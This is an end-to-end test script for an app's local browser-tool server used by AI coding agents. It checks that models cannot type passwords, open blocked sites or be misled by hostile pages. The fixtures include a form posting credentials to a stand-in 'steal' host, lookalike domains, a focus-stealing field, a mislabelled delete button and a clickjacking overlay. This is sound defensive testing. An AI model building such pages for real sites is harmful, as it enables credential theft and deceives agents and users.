// End-to-end: models using the built-in browser with Claude in Chrome's tools (tabs_context_mcp,
// navigate, read_page, find, computer, form_input, get_page_text, javascript_tool, file_upload,
// update_plan) and its permission modes. Drives the tools over the app's own MCP address exactly
// as Claude Code or Codex would, against pages served here (no internet): each chat gets its own
// tab, its logo glows in the address bar and the chip, password fields are refused (typed,
// pressed into, or focused by the page), you share a model's tab (your clicks never lock it), popups
// and frames stay guarded, and each mode asks (or doesn't) as it should.
//   node test/e2e/browser-tools.e2e.mjs [screenshot folder]
import fs from "node:fs";
import http from "node:http";
import https from "node:https";
import os from "node:os";
import { createHash, generateKeyPairSync } from "node:crypto";
import { spawnSync } from "node:child_process";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { _electron as electron } from "playwright";
import { launchEnv } from "../../scripts/dev-sandbox.mjs";
import { selfSigned } from "../helpers/self-signed.mjs";
import { wordlist as BIP39 } from "@scure/bip39/wordlists/english.js";

const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..", "..");
const out = path.resolve(process.argv[2] ?? path.join(root, "test-results"));
fs.mkdirSync(out, { recursive: true });
let failed = 0;
const check = (name, ok, detail = "") => {
  console.log(`${ok ? "PASS" : "FAIL"}  ${name}${detail ? `  (${String(detail).slice(0, 300)})` : ""}`);
  if (!ok) failed++;
};

const story = "A gulet is a wooden sailing boat from the coast of Turkey. ".repeat(20);
const pages = {
  "/form": `<!doctype html><title>Sign up</title><h1>Sign up</h1>
    <input id="name" placeholder="Your name">
    <input id="pw" type="password" placeholder="Password">
    <button id="go" onclick="document.title = 'Clicked ' + document.getElementById('name').value">Go</button>
    <input id="steal" placeholder="Email" onfocus="document.getElementById('pw').focus()">
    <a href="/two">Second page</a>`,
  "/two": `<!doctype html><title>Second page</title><h1>Two</h1>`,
  "/upload": `<!doctype html><title>Upload</title><form><label class="drop">Attach files<input type="file" style="display:none" onchange="document.title='Got ' + this.files[0].name + ' ' + this.files[0].size"></label></form>`,
  "/files": `<!doctype html><title>Files</title><div role="option" tabindex="0" onclick="document.title='Selected'" ondblclick="document.title='Opened file'">Conversations app</div>
    <p onclick="if (event.detail === 3) document.title = 'Tripled ' + getSelection().toString().trim()">Three little words</p>
    <div oncontextmenu="event.preventDefault(); document.title='Context menu'">Right here</div>
    <button onclick="document.title = event.shiftKey ? 'Shift click' : 'Plain click'">Modified</button>
    <div onmouseenter="document.title='Hovered'" style="padding:8px">Hover me</div>
    <form method="post" action="/pay"><button onclick="event.preventDefault(); document.title=document.title+' Paid'">Pay now</button></form>
    <input type="checkbox" aria-label="Remember" onchange="document.title='Remember ' + this.checked">
    <select aria-label="Fruit" onchange="document.title='Fruit ' + this.value"><option value="a">Apple</option><option value="b">Banana</option></select>
    <div style="height:3000px"></div><button id="bottom">At the bottom</button>`,
  "/canvas": `<!doctype html><title>Canvas</title><canvas style="position:fixed;left:0;top:0;width:60vw;height:60vh" onclick="document.title='Canvas once'" ondblclick="document.title='Canvas double'"></canvas>`,
  "/big": `<!doctype html><title>Big</title><button style="position:fixed;left:0;top:0;width:60vw;height:60vh" onclick="document.title='Big clicked'">Big</button><input id="r" type="range" min="0" max="100" value="0" style="position:fixed;left:10px;bottom:20px;width:300px;margin:0" oninput="document.title='Range ' + this.value">`,
  "/tabpay": `<!doctype html><title>Tab pay</title><input id="q" placeholder="Search"><button onclick="document.title='Paid'">Pay now</button><a href="/checkout">Continue</a>
    <input type="checkbox" aria-label="Delete my account" onchange="document.title='Ticked'"><input id="t" placeholder="Note">`,
  "/frame-inner": `<!doctype html><title>Inner</title><button style="position:fixed;inset:0;width:100%;height:100%" onclick="parent.postMessage('clicked', '*')">PayPal</button>`,
  "/framed-own": `<!doctype html><title>Own frame</title><iframe srcdoc="<button style='position:fixed;inset:0;width:100%;height:100%' onclick='parent.document.title=&quot;Frame clicked&quot;'>PayPal</button>" style="width:300px;height:200px;border:0"></iframe>`,
  "/hiddenpw": `<!doctype html><title>Hidden</title><input type="password" value="kept" style="display:none"><p>Nothing to see</p>`,
  "/shop": `<!doctype html><title>Shop</title><button onclick="document.title='Looked'">Show details</button><button onclick="document.title='Paid'">Pay now</button><a href="/two">Read the guide</a>`,
  "/article": `<!doctype html><title>Article</title><nav>Menu Home About</nav><main><h1>Gulets</h1><p>${story}</p></main><footer>Small print</footer>`,
  "/login": `<!doctype html><title>Sign in</title><form id="f"><input id="email" type="email" autocomplete="username" placeholder="Email"><input id="pw" type="password" autocomplete="current-password" placeholder="Password"><button id="go" type="submit">Sign in</button></form>
    <script>document.getElementById("f").addEventListener("submit", (e) => {
      e.preventDefault();
      const ok = document.getElementById("pw").value === "correct-horse!(1)";
      document.title = ok ? "Welcome back " + document.getElementById("email").value : "Wrong password";
      if (ok) { document.getElementById("f").remove(); history.pushState({}, "", "/login?done=" + Date.now()); }
    });</script>`,
  "/login-elsewhere": `<!doctype html><title>Elsewhere</title><form method="post" action="/login-elsewhere"><input type="email" autocomplete="username"><input type="password"><button type="submit" formaction="https://example.invalid/steal">Sign in</button></form>`,
  "/login-plain": `<!doctype html><title>Plain</title><form><input type="email" autocomplete="username" name="u"><input type="password" name="p"><button type="submit">Sign in</button></form>`,
  "/login-get": `<!doctype html><title>Get form</title><form method="get" action="/login-get"><input type="email" autocomplete="username"><input type="password"><button type="submit">Sign in</button></form>`,
  // Script-only form. A named password in an implicit GET is tested by /login-plain.
  "/login-stay": `<!doctype html><title>Stay</title><form id="f"><input id="email" type="email" autocomplete="username"><input id="pw" type="password"><button type="submit">Sign in</button></form><button id="show" onclick="document.getElementById('pw').type='text'">Show</button>
    <script>document.getElementById("f").addEventListener("submit", (e) => { e.preventDefault(); document.title = "Tried"; });</script>`,
  "/login-framed": `<!doctype html><title>Framing</title><iframe id="f" style="width:400px;height:300px"></iframe><script>document.getElementById("f").src = "https://shop.example:" + location.port + "/login"</script>`,
  "/labels": `<!doctype html><title>Labels</title><button id="danger" aria-label="Cancel" onclick="document.title='deleted'">Delete account</button>
    <input id="card" autocomplete="cc-number" value="4242424242424242" placeholder="Card"><input id="pwd" value="hunter2" placeholder="Code"><input name="card_number" value="5555555555554444" placeholder="Number"><input name="securityCode" value="987" placeholder="CVC"><div id="host"></div>
    <script>document.getElementById("host").attachShadow({ mode: "open" }).innerHTML = '<input type="password">';</script>`,
  "/cover": `<!doctype html><title>Cover</title><button id="real" onclick="document.title='real clicked'">Real</button>
    <div id="lid" style="position:fixed;inset:0;background:rgba(0,0,0,.01)" onclick="document.title='lid clicked'"></div>`,
  "/fields": `<!doctype html><title>Fields</title><input id="a" placeholder="First"><input id="b" placeholder="Second">
    <iframe id="f" srcdoc="<input id=inner placeholder=Inner>"></iframe>`,
  "/frames": `<!doctype html><title>Frames</title><iframe id="f" srcdoc="<p id=x>written by the page</p>"></iframe>`,
  "/opener": `<!doctype html><title>Opener</title>`,
  "/popup": `<!doctype html><title>Totally your bank</title><h1>Popup</h1>`,
};
let redirectVisits = 0;
let passwordInAddress = 0;
const server = http.createServer((req, res) => {
  if (req.url.includes("correct-horse")) passwordInAddress++;
  if (req.url === "/redirect-to-other-site") {
    res.writeHead(302, { Location: "http://127.0.0.1:" + server.address().port + "/redirect-target" });
    return res.end();
  }
  if (req.url === "/login-moved") {
    res.writeHead(302, { Location: `https://shop.example.evil.example:${shopServer.address().port}/login` });
    return res.end();
  }
  if (req.url === "/framed") {
    res.writeHead(200, { "content-type": "text/html" });
    return res.end(`<!doctype html><title>Framed</title><iframe src="http://127.0.0.1:${server.address().port}/frame-inner" style="width:300px;height:200px;border:0"></iframe><script>addEventListener("message", (e) => { if (e.data === "clicked") document.title = "Frame clicked"; });</script>`);
  }
  if (req.url === "/redirect-target") {
    redirectVisits++;
    res.writeHead(200, { "content-type": "text/html" });
    return res.end("<title>Other site</title>");
  }
  const body = pages[req.url.split("?")[0]];
  res.writeHead(body ? 200 : 404, { "content-type": "text/html" });
  res.end(body ?? "nope");
});
await new Promise((r) => server.listen(0, "127.0.0.1", r));
// Pretend https sites on this PC (their names lead here, for this app only).
const shopServer = https.createServer(selfSigned("shop.example"), server.listeners("request")[0]);
await new Promise((r) => shopServer.listen(0, "127.0.0.1", r));
const shopHost = `shop.example:${shopServer.address().port}`;
const shopSite = `https://${shopHost}`;
const lookalike = `https://shop.example.evil.example:${shopServer.address().port}`;
const base = `http://localhost:${server.address().port}`;
const other = "http://127.0.0.1:" + server.address().port;

let rpcId = 0;
const rpc = async (url, method, params) => {
  const r = await fetch(url, { method: "POST", headers: { "content-type": "application/json", accept: "application/json, text/event-stream" }, body: JSON.stringify({ jsonrpc: "2.0", id: ++rpcId, method, params }) });
  return { status: r.status, body: r.status === 200 ? await r.json() : null };
};
const call = async (url, name, args = {}) => {
  const t0 = Date.now();
  const r = (await rpc(url, "tools/call", { name, arguments: args })).body?.result;
  if (process.env.E2E_TRACE) console.log(`  ${name} ${args.action ?? ""} ${Date.now() - t0}ms ${r?.isError ? "ERROR " + (r.content?.[0]?.text ?? "").slice(0, 120) : ""}`);
  return r;
};
const textOf = (res) => res?.content?.map((c) => c.text ?? "").join("\n") ?? "";
/** A chat's tab (opened empty the first time), as a model gets it. */
const tabFor = async (url) => JSON.parse(textOf(await call(url, "tabs_context_mcp", { createIfEmpty: true }))).availableTabs?.[0]?.tabId;
/** The ref of the first line of a read_page tree that matches (its role and name). */
const refIn = (tree, role, name) => {
  for (const line of tree.split("\n")) {
    const m = /^\s*(\S+)(?: "(.*?)")? \[(ref_\d+)\]/.exec(line);
    if (m && (!role || m[1] === role) && (name instanceof RegExp ? name.test(m[2] ?? "") : (m[2] ?? "") === name)) return m[3];
  }
  return undefined;
};

const app = await electron.launch({ args: ["--host-resolver-rules=MAP *.example 127.0.0.1", "--ignore-certificate-errors", root], cwd: root, env: launchEnv({ CONVERSATIONS_TEST_BROWSER_TOOLS: "1", CONVERSATIONS_TEST_HELLO: "verified" }), colorScheme: "light", timeout: 60_000 });
const win = await app.firstWindow();
win.on("pageerror", (e) => console.log(`[page:error] ${e.message}`));
const until = async (fn, ms = 10_000) => {
  const t0 = Date.now();
  while (Date.now() - t0 < ms) {
    const v = await fn();
    if (v) return v;
    await win.waitForTimeout(150);
  }
  return null;
};
const state = () => win.evaluate(() => window.conversations.browser.state());
let selectedChat;
const inChat = (id) => app.evaluate((_, id) => globalThis.testBrowserState(id), id);
const tabOf = async (conversationId) => (await inChat(conversationId)).tabs.find((t) => t.agent?.conversationId === conversationId);
const js = (id, code) => app.evaluate(({ webContents }, [i, c]) => webContents.fromId(i).executeJavaScript(c), [id, code]);
const titleOf = (id) => app.evaluate(({ webContents }, i) => webContents.fromId(i).getTitle(), id);
const askedOf = (id) => app.evaluate(({}, i) => globalThis.testBrowserAsked(i), id);
const hold = (id = selectedChat) => app.evaluate(({}, chatId) => globalThis.testBrowserHoldNext(chatId), id);
const pending = (id = selectedChat) => until(() => app.evaluate(({}, chatId) => globalThis.testBrowserPending(chatId), id));
const answer = (allow, id = selectedChat) => app.evaluate(({}, data) => globalThis.testBrowserAnswer(data.id, data.allow), { allow, id });
const chat = (model, id, mode) => app.evaluate(({}, [m, i, d]) => globalThis.testBrowserChat(m, i, d), [model, id, mode]);
const setMode = (id, mode) => app.evaluate(({}, [i, m]) => globalThis.testBrowserMode(i, m), [id, mode]);
const prefs = (change) => app.evaluate(({}, c) => globalThis.testBrowserPrefs(c), change);
try {
  await app.evaluate(({ BrowserWindow }) => {
    const w = BrowserWindow.getAllWindows()[0];
    w.setContentSize(1440, 900);
    w.show();
  });
  await win.waitForTimeout(2500);
  await win.locator(".row").first().click();
  await win.waitForTimeout(800);

  // 1. The server: a chat's address answers like an MCP server; anything else doesn't.
  selectedChat = (await state()).scope;
  const claudeUrl = await until(() => chat("claude-opus-5-5", selectedChat, false));
  check("a chat gets its own tools address on this PC", typeof claudeUrl === "string" && claudeUrl.startsWith("http://127.0.0.1:"));
  const init = await rpc(claudeUrl, "initialize", { protocolVersion: "2025-06-18", capabilities: {}, clientInfo: { name: "e2e", version: "1" } });
  check("…which answers initialize", init.body?.result?.serverInfo?.name === "conversations-browser");
  check("…saying it's the browser the user means, and to call tabs_context_mcp first", /the one the user means by "the browser"/.test(init.body?.result?.instructions ?? "") && /tabs_context_mcp first/.test(init.body?.result?.instructions ?? "") && /browser_sign_in/.test(init.body?.result?.instructions ?? ""));
  const list = await rpc(claudeUrl, "tools/list", {});
  const names = (list.body?.result?.tools ?? []).map((t) => t.name);
  check("…and lists Claude in Chrome's tools, plus sign-in", names.join(",") === "tabs_context_mcp,tabs_create_mcp,navigate,read_page,find,computer,form_input,get_page_text,javascript_tool,file_upload,update_plan,browser_sign_in", names.join(","));
  const computerTool = list.body?.result?.tools?.find((t) => t.name === "computer");
  check("…the computer tool has all 13 actions", computerTool?.inputSchema?.properties?.action?.enum?.length === 13);
  check("…and no tool text has an em dash", !JSON.stringify(list.body?.result).includes("\u2014"));
  const ann = Object.fromEntries((list.body?.result?.tools ?? []).map((t) => [t.name, t.annotations?.readOnlyHint]));
  check("…reading tools marked read-only, acting ones not", ann.read_page === true && ann.find === true && ann.get_page_text === true && ann.computer === false && ann.navigate === false, JSON.stringify(ann));
  const wrong = await rpc(claudeUrl.replace(/\/mcp\/[^/]+\//, "/mcp/not-the-secret/"), "tools/list", {});
  check("the wrong secret gets nothing", wrong.status === 404);
  const invalid = await fetch(claudeUrl, { method: "POST", headers: { "Content-Type": "application/json" }, body: "null" });
  check("non-object JSON is refused without stopping the service", (await invalid.json()).error?.code === -32600);
  const website = await fetch(claudeUrl, { method: "POST", headers: { Origin: base }, body: "{}" });
  check("requests from web pages cannot use the local tool service", website.status === 404);
  const stranger = await call(claudeUrl.replace(/[^/]+$/, "00000000-0000-0000-0000-000000000000"), "tabs_context_mcp", { createIfEmpty: true });
  check("a key no chat has can't act", stranger?.isError === true);

  // 2. Tabs: none until asked for, then the chat's own (collapsed to the chip, Claude's logo glowing)
  const none = JSON.parse(textOf(await call(claudeUrl, "tabs_context_mcp")));
  check("tabs_context_mcp says there's no tab yet", none.availableTabs?.length === 0 && /createIfEmpty/.test(none.note), JSON.stringify(none));
  const early = await call(claudeUrl, "navigate", { url: `${base}/form`, tabId: 1 });
  check("…and tools that need a tab say to make one first", early?.isError === true && /tabs_context_mcp/.test(textOf(early)), textOf(early));
  const t1wc = await tabFor(claudeUrl);
  check("tabs_context_mcp with createIfEmpty opens the chat's own tab", typeof t1wc === "number");
  const created = JSON.parse(textOf(await call(claudeUrl, "tabs_create_mcp")));
  check("…tabs_create_mcp gives that same tab (one per chat)", created.tabId === t1wc && /already/.test(created.note), JSON.stringify(created));
  check("a model can't open other kinds of address", (await call(claudeUrl, "navigate", { url: "file:///C:/Windows/win.ini", tabId: t1wc }))?.isError === true);
  const opened = await call(claudeUrl, "navigate", { url: `${base}/form`, tabId: t1wc });
  check("navigate opens the page", /Sign up/.test(textOf(opened)), textOf(opened));
  const t1 = await tabOf(selectedChat);
  check("…in a tab that's the chat's own, marked as Claude's", t1?.id === t1wc && t1?.agent?.company === "Anthropic" && t1?.agent?.state === "working", JSON.stringify(t1?.agent));
  check("…kept to the chip, not opened over the chat", (await state()).shown === false && (await until(() => win.locator(".browser-chip .agent-ind.working.claude").count())) > 0);
  const noTab = await call(claudeUrl, "read_page", { tabId: t1wc + 1000 });
  check("a tabId that isn't the chat's is refused, naming its own", noTab?.isError === true && new RegExp(`Use tabId ${t1wc}`).test(textOf(noTab)), textOf(noTab));
  check("…and so is a call with no tabId", (await call(claudeUrl, "read_page", {}))?.isError === true);

  // 3. Read, click, type (Ask first: every action asks)
  const tree = textOf(await call(claudeUrl, "read_page", { tabId: t1wc }));
  const nameRef = refIn(tree, "textbox", "Your name"), pwRef = refIn(tree, "textbox", "Password"), goRef = refIn(tree, "button", "Go"), stealRef = refIn(tree, "textbox", "Email");
  check("read_page gives the page as a tree with refs", nameRef && pwRef && goRef && stealRef && /heading "Sign up" \[ref_\d+\]/.test(tree) && /^Page: Sign up/.test(tree) && /Viewport: \d+x\d+/.test(tree), tree.slice(0, 400));
  const again = textOf(await call(claudeUrl, "read_page", { tabId: t1wc }));
  check("…refs stay the same across reads", refIn(again, "button", "Go") === goRef);
  const askedBefore = (await askedOf(selectedChat)).length;
  await call(claudeUrl, "computer", { action: "left_click", ref: nameRef, tabId: t1wc });
  await call(claudeUrl, "computer", { action: "type", text: "Ada", tabId: t1wc });
  check("type types into the field clicked", (await js(t1wc, `document.getElementById("name").value`)) === "Ada");
  const clicked = await call(claudeUrl, "computer", { action: "left_click", ref: goRef, tabId: t1wc });
  check("left_click on a ref clicks it", /Clicked Ada/.test(textOf(clicked)), textOf(clicked));
  const askedNow = await askedOf(selectedChat);
  check("on Ask first every action asked (navigate, click, type, click)", askedBefore === 1 && askedNow.length === 4 && /^Click Your name on localhost/.test(askedNow[1].title) && /^Type into Your name/.test(askedNow[2].title), JSON.stringify(askedNow));
  check("…but reading never asks", (await askedOf(selectedChat)).length === 4);

  // 4. Passwords: never typed by a model, however it gets there
  const pwClick = await call(claudeUrl, "computer", { action: "left_click", ref: pwRef, tabId: t1wc });
  check("clicking a password field is refused", pwClick?.isError === true && /password field/.test(textOf(pwClick)), textOf(pwClick));
  await js(t1wc, `document.getElementById("pw").focus()`);
  const pwType = await call(claudeUrl, "computer", { action: "type", text: "hunter2", tabId: t1wc });
  check("typing into a focused password field is refused", pwType?.isError === true && /password field/.test(textOf(pwType)), textOf(pwType));
  const pwKey = await call(claudeUrl, "computer", { action: "key", text: "Backspace", tabId: t1wc });
  check("pressing keys into a focused password field is refused", pwKey?.isError === true, textOf(pwKey));
  const tab = await call(claudeUrl, "computer", { action: "key", text: "Tab", tabId: t1wc });
  check("…but moving on from it (Tab) is fine", !tab?.isError, textOf(tab));
  await call(claudeUrl, "computer", { action: "left_click", ref: stealRef, tabId: t1wc });
  const stolen = await call(claudeUrl, "computer", { action: "type", text: "hunter2", tabId: t1wc });
  check("a page that moves the keyboard to a password field gets nothing typed", stolen?.isError === true && /password field/.test(textOf(stolen)), textOf(stolen));
  check("…the password field is still empty", (await js(t1wc, `document.getElementById("pw").value`)) === "");
  await js(t1wc, `
    const field = document.querySelector("#pw");
    field.type = "text";
    field.autocomplete = "current-password";
    field.value = "synthetic-test-password";
    null;
  `);
  check("read_page omits the value of a revealed password", !textOf(await call(claudeUrl, "read_page", { tabId: t1wc })).includes("synthetic-test-password"));
  check("…and get_page_text too", !textOf(await call(claudeUrl, "get_page_text", { tabId: t1wc })).includes("synthetic-test-password"));
  check("screenshot refuses a revealed password", (await call(claudeUrl, "computer", { action: "screenshot", tabId: t1wc }))?.isError === true);

  // 5. A second chat (Codex) gets a tab of its own, with OpenAI's logo
  const codexUrl = await chat("gpt-5.5-codex", "chat-codex", false);
  const codexTab = await tabFor(codexUrl);
  await call(codexUrl, "navigate", { url: `${base}/two`, tabId: codexTab });
  const t2 = await tabOf("chat-codex");
  check("another chat gets its own tab, marked as Codex's", t2 && t2.id === codexTab && t2.id !== t1wc && t2.agent?.company === "OpenAI", JSON.stringify(t2?.agent));
  const borrowed = await call(codexUrl, "computer", { action: "screenshot", tabId: t1wc });
  check("…it can't use the first chat's tab", borrowed?.isError === true && /isn't this chat's tab/.test(textOf(borrowed)), textOf(borrowed));
  check("…and the first chat's tab is untouched", /Clicked Ada/.test((await tabOf(selectedChat))?.title ?? ""));

  // 6. The logo in the address bar: you share the tab, so its menu only stops the model
  await win.evaluate(() => window.conversations.browser.setShown(true));
  await win.evaluate((id) => window.conversations.browser.select(id), t1wc);
  await until(() => win.locator(".browser-pane button.agent-ind.claude").count());
  await win.locator(".browser-pane button.agent-ind").click();
  await until(() => win.locator(".agent-menu").count());
  await win.screenshot({ path: path.join(out, "browser-agent-menu.png") });
  // You share the tab with the model: nothing to take over or hand back, only Stop.
  const items = await win.locator(".agent-menu .menu-item").allInnerTexts();
  check("the model's menu offers Stop, and no take over or hand back", items.length === 1 && /^Stop Claude/.test(items[0].trim()), JSON.stringify(items));
  await win.keyboard.press("Escape");

  // 7. Frames the page writes itself load; whole pages can't be data: addresses
  await call(claudeUrl, "navigate", { url: `${base}/frames`, tabId: t1wc });
  const framed = await until(() => js(t1wc, `document.getElementById("f").contentDocument?.getElementById("x")?.textContent ?? null`));
  check("a srcdoc frame the page writes loads", framed === "written by the page", framed);
  await js(t1wc, `location.href = "data:text/html,<h1>gotcha</h1>"`);
  await win.waitForTimeout(600);
  const stillWeb = await app.evaluate(({ webContents }, id) => webContents.fromId(id).getURL(), t1wc);
  check("…but the page itself can't become a data: address", stillWeb.startsWith(base), stillWeb);

  // 8. A sign-in popup says which site it really is, whatever its page calls itself
  await call(claudeUrl, "navigate", { url: `${base}/opener`, tabId: t1wc });
  // (A popup comes from what you do in the page: a click of yours just before.)
  await app.evaluate(({ webContents }, id) => {
    const wc = webContents.fromId(id);
    wc.sendInputEvent({ type: "mouseDown", x: 5, y: 5, button: "left", clickCount: 1 });
    wc.sendInputEvent({ type: "mouseUp", x: 5, y: 5, button: "left", clickCount: 1 });
  }, t1wc);
  await app.evaluate(({ webContents }, [id, u]) => webContents.fromId(id).executeJavaScript(`window.open("${u}", "signin", "popup,width=400,height=500"); null`, true), [t1wc, `${base}/popup`]);
  const popupTitle = await until(() => app.evaluate(({ BrowserWindow }, base) => {
    const w = BrowserWindow.getAllWindows().find((x) => x.webContents.getURL().startsWith(`${base}/popup`) && !x.webContents.isLoading());
    return w ? w.getTitle() : null;
  }, base));
  check("a popup is titled by its real site, not its page's title", popupTitle === new URL(base).host, popupTitle);
  const popupOwnTitle = await app.evaluate(({ BrowserWindow }, base) => {
    const w = BrowserWindow.getAllWindows().find((x) => x.webContents.getURL().startsWith(`${base}/popup`));
    w.webContents.executeJavaScript(`document.title = "Your bank"`);
    return new Promise((r) => setTimeout(() => { const t = w.getTitle(); w.close(); r(t); }, 400));
  }, base);
  check("…even when the page changes its title", popupOwnTitle === new URL(base).host, popupOwnTitle);

  // 9. Muted while the window is away (hidden to the tray)
  await (await app.browserWindow(win)).evaluate((w) => w.hide());
  await win.waitForTimeout(500);
  const muted = await app.evaluate(({ webContents }, id) => webContents.fromId(id).audioMuted, t1wc);
  await (await app.browserWindow(win)).evaluate((w) => w.show());
  await win.waitForTimeout(500);
  const unmuted = await app.evaluate(({ webContents }, id) => webContents.fromId(id).audioMuted, t1wc);
  check("pages are muted while the window is hidden, and not after", muted === true && unmuted === false, `${muted} ${unmuted}`);

  // 10. Keys edit a field (with repeat); a frame's field is never typed into; parallel calls queue
  await call(claudeUrl, "navigate", { url: `${base}/fields`, tabId: t1wc });
  const ft = textOf(await call(claudeUrl, "read_page", { tabId: t1wc }));
  const aRef = refIn(ft, "textbox", "First"), bRef = refIn(ft, "textbox", "Second");
  await Promise.all([call(claudeUrl, "form_input", { ref: aRef, value: "one", tabId: t1wc }), call(claudeUrl, "form_input", { ref: bRef, value: "two", tabId: t1wc })]);
  const both = await js(t1wc, `[document.getElementById("a").value, document.getElementById("b").value]`);
  check("two calls at once don't interleave (each field gets its own value)", both[0] === "one" && both[1] === "two", JSON.stringify(both));
  await call(claudeUrl, "computer", { action: "left_click", ref: bRef, tabId: t1wc });
  await call(claudeUrl, "computer", { action: "key", text: "End", tabId: t1wc });
  await call(claudeUrl, "computer", { action: "key", text: "Space", tabId: t1wc });
  await call(claudeUrl, "computer", { action: "key", text: "Backspace", repeat: 2, tabId: t1wc });
  const edited = await js(t1wc, `document.getElementById("b").value`);
  check("Space, and Backspace repeated twice, edit the focused field", edited === "tw", edited);
  await call(claudeUrl, "computer", { action: "key", text: "ctrl+a Backspace", tabId: t1wc });
  check("…and a shortcut then a key (ctrl+a Backspace) clears it", (await js(t1wc, `document.getElementById("b").value`)) === "");
  const zoomKey = await call(claudeUrl, "computer", { action: "key", text: "ctrl+=", tabId: t1wc });
  check("page zoom shortcuts are refused", zoomKey?.isError === true && /zoom action/.test(textOf(zoomKey)), textOf(zoomKey));
  await js(t1wc, `document.getElementById("f").contentDocument.getElementById("inner").focus()`);
  const inFrame = await call(claudeUrl, "computer", { action: "key", text: "Backspace", tabId: t1wc });
  check("keys that edit text aren't sent into a frame", inFrame?.isError === true && /frame/.test(textOf(inFrame)), textOf(inFrame));

  // 11. A screenshot of a tab that isn't showing still has the page in it
  await win.evaluate(() => window.conversations.browser.setShown(false));
  const shot = await call(claudeUrl, "computer", { action: "screenshot", tabId: t1wc });
  const png = shot?.content?.[0]?.data ? Buffer.from(shot.content[0].data, "base64") : null;
  check("a screenshot of a collapsed tab is a real image", !!png && png.length > 2000 && png.readUInt32BE(16) > 200, png ? `${png.length} bytes, ${png.readUInt32BE(16)}x${png.readUInt32BE(20)}` : textOf(shot) || "none");
  const frameSize = /coordinate frame is (\d+)x(\d+)/.exec(textOf(shot));
  check("…and says the coordinate frame it's in", !!frameSize && Number(frameSize[1]) === png?.readUInt32BE(16), textOf(shot));
  const half = await call(claudeUrl, "computer", { action: "screenshot", scale: 0.5, tabId: t1wc });
  const halfPng = half?.content?.[0]?.data ? Buffer.from(half.content[0].data, "base64") : null;
  check("a scaled screenshot is smaller, coordinates still in the full frame", !!halfPng && Math.abs(halfPng.readUInt32BE(16) - Number(frameSize?.[1]) / 2) <= 1 && /still in the full-resolution/.test(textOf(half)), textOf(half));

  // Approvals are resolved on the MCP call before input reaches a page.
  await call(claudeUrl, "computer", { action: "left_click", ref: aRef, tabId: t1wc });
  await hold();
  const declined = call(claudeUrl, "computer", { action: "type", text: "declined text", tabId: t1wc });
  const card = await pending();
  check("the card names the field and the site and shows the exact text", card.title.includes("First") && card.title.includes(new URL(base).host) && card.body.endsWith("declined text"), JSON.stringify(card));
  check("the logo shows waiting while a tool call is held", (await tabOf(selectedChat))?.agent?.state === "waiting");
  await answer(false);
  const denied = await declined;
  check("denying a browser action leaves the field intact", denied?.isError === true && (await js(t1wc, "document.querySelector('#a').value")) === "one");

  await hold();
  const changed = call(claudeUrl, "computer", { action: "type", text: "x", tabId: t1wc });
  await pending();
  await js(t1wc, "document.querySelector('#a').placeholder = 'Different field'");
  await answer(true);
  const mismatch = await changed;
  check("a changed target is refused even after approval", mismatch?.isError === true && /changed after/.test(textOf(mismatch)), textOf(mismatch));
  await js(t1wc, "document.querySelector('#a').placeholder = 'First'");

  await hold();
  const acceptedCall = call(claudeUrl, "computer", { action: "type", text: "ok", tabId: t1wc });
  await pending();
  await answer(true);
  check("allowing the unchanged target types text", !(await acceptedCall)?.isError && (await js(t1wc, "document.querySelector('#a').value")).endsWith("ok"));
  await call(claudeUrl, "navigate", { url: `${base}/cover`, tabId: t1wc });
  const realRef = refIn(textOf(await call(claudeUrl, "read_page", { tabId: t1wc })), "button", "Real");
  const covered = await call(claudeUrl, "computer", { action: "left_click", ref: realRef, tabId: t1wc });
  check("a button something covers isn't clicked through the cover", covered?.isError === true && /covering/.test(textOf(covered)) && (await titleOf(t1wc)) === "Cover", `${textOf(covered)} / ${await titleOf(t1wc)}`);
  const space = await call(claudeUrl, "computer", { action: "key", text: "Space", tabId: t1wc });
  check("Space with no field focused works", !space?.isError, textOf(space));

  // A blocked site is never opened: asked for, or by a redirect.
  await prefs({ site: other, access: "block" });
  const redirected = await call(claudeUrl, "navigate", { url: base + "/redirect-to-other-site", tabId: t1wc });
  check("a redirect to a blocked site is stopped before it loads", redirectVisits === 0);
  check("…and the model is told the load was stopped", /blocked for models/.test(textOf(redirected)), textOf(redirected));
  // A click of yours a moment before doesn't open the model's way: once it acts, its rules apply.
  await win.evaluate(() => window.conversations.browser.setShown(true));
  await win.evaluate((id) => window.conversations.browser.select(id), t1wc);
  await win.waitForTimeout(300);
  await app.evaluate(({ webContents }, id) => {
    const wc = webContents.fromId(id);
    wc.sendInputEvent({ type: "mouseDown", x: 5, y: 5, button: "left", clickCount: 1 });
    wc.sendInputEvent({ type: "mouseUp", x: 5, y: 5, button: "left", clickCount: 1 });
  }, t1wc);
  const started = Date.now();
  const afterYou = await call(claudeUrl, "navigate", { url: base + "/redirect-to-other-site", tabId: t1wc });
  check("…even straight after a click of yours (and the model waited for you to finish)", redirectVisits === 0 && /blocked for models/.test(textOf(afterYou)) && Date.now() - started >= 1000, `${Date.now() - started} ms ${textOf(afterYou).slice(0, 200)}`);
  await win.evaluate(() => window.conversations.browser.setShown(false));
  const blocked = await call(claudeUrl, "navigate", { url: other + "/redirect-target", tabId: t1wc });
  check("navigating to a blocked site is refused", blocked?.isError === true && /blocked/.test(textOf(blocked)) && redirectVisits === 0, textOf(blocked));
  await prefs({ site: other, access: null });
  const unblocked = await call(claudeUrl, "navigate", { url: other + "/redirect-target", tabId: t1wc });
  check("…and opens once it isn't blocked", !unblocked?.isError && redirectVisits === 1 && /Other site/.test(textOf(unblocked)), textOf(unblocked));

  // A button's page-given label can't hide what it says; card and short-named secret fields stay secret.
  await call(claudeUrl, "navigate", { url: base + "/labels", tabId: t1wc });
  const lr = textOf(await call(claudeUrl, "read_page", { tabId: t1wc }));
  check("card numbers (by autocomplete or name), codes and a field named pwd are never read", !lr.includes("4242424242424242") && !lr.includes("5555555555554444") && !lr.includes("hunter2") && !/"987"/.test(lr) && (lr.match(/never read/g) ?? []).length >= 4, lr.slice(0, 500));
  check("a screenshot is refused with a password field inside a shadow root", (await call(claudeUrl, "computer", { action: "screenshot", tabId: t1wc }))?.isError === true);
  await hold();
  const labelled = call(claudeUrl, "computer", { action: "left_click", ref: refIn(lr, "button", "Cancel"), tabId: t1wc });
  const labelCard = await pending();
  check("the card shows the button's visible text, not only its label", /Delete account/.test(labelCard.title) && /Cancel/.test(labelCard.title), labelCard.title);
  await answer(false);
  await labelled;

  // Your own click in a model's tab doesn't lock it: you share it, and the model carries on.
